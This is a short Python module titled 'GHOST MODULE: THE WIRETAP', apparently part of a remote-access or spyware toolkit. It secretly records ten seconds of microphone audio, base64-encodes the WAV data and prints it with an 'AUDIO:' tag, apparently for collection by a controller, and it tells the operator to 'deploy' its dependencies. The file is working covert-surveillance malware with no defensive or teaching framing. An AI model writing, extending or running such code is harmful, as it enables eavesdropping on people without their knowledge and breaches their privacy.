# GHOST MODULE: THE WIRETAP (Audio Surveillance)
import platform
import threading
import time
import base64
import os

try:
    # Attempt to use sounddevice (ideal) or pyaudio
    # If not found, we fall back to ctypes for Windows (hardcore mode)
    import sounddevice as sd
    import numpy as np
    import scipy.io.wavfile as wav
    import io

    DURATION = 10  # Seconds to record
    FS = 44100     # Sample rate

    print(f"[Wiretap] Recording for {DURATION} seconds...")
    
    recording = sd.rec(int(DURATION * FS), samplerate=FS, channels=1)
    sd.wait()  # Wait until recording is finished
    
    # Save to memory buffer
    buffer = io.BytesIO()
    wav.write(buffer, FS, recording)
    
    # Encode
    audio_b64 = base64.b64encode(buffer.getvalue()).decode()
    print(f"AUDIO:{audio_b64}")

except ImportError:
    # Fallback or Error
    print("[!] Error: 'sounddevice' or 'numpy' not found. Deploy dependencies first.")
    
except Exception as e:
    print(f"[!] Wiretap Error: {e}")
